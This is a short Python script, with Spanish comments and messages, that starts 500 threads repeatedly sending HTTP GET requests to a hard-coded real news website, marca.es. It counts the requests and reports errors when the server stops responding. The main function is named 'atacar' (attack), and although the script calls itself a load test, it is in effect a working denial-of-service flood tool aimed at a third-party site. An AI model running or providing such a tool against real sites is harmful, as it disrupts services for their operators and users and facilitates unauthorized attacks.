import threading
import requests
import time

TARGET_URL = "https://marca.es/" 
NUM_THREADS = 500

# Contador global thread-safe
counter_lock = threading.Lock()
request_count = 0
error_count = 0
stop_event = threading.Event()

def atacar():
    global request_count, error_count
    while not stop_event.is_set():
        try:
            response = requests.get(TARGET_URL)
            with counter_lock:
                request_count += 1
                count = request_count
            print(f"[{count}] Petición enviada! Estado: {response.status_code}")
            time.sleep(0.01) 
        except requests.exceptions.RequestException as e:
            with counter_lock:
                error_count += 1
            print(f"ERROR: El servidor no responde o está caído. ({e})")
            break

threads = []

print(f"Iniciando prueba de carga contra {TARGET_URL} con {NUM_THREADS} hilos...")

for i in range(NUM_THREADS):
    t = threading.Thread(target=atacar)
    t.daemon = True  
    threads.append(t)
    t.start()

try:
    while True:
        time.sleep(1)
        with counter_lock:
            print(f"\n--- Peticiones: {request_count} | Errores: {error_count} ---")
except KeyboardInterrupt:
    print("\nDeteniendo hilos...")
    stop_event.set()
    time.sleep(1)
    with counter_lock:
        total = request_count
        errors = error_count
    print(f"Prueba detenida por el usuario.")
    print(f"Total peticiones enviadas: {total}")
    print(f"Total errores: {errors}")
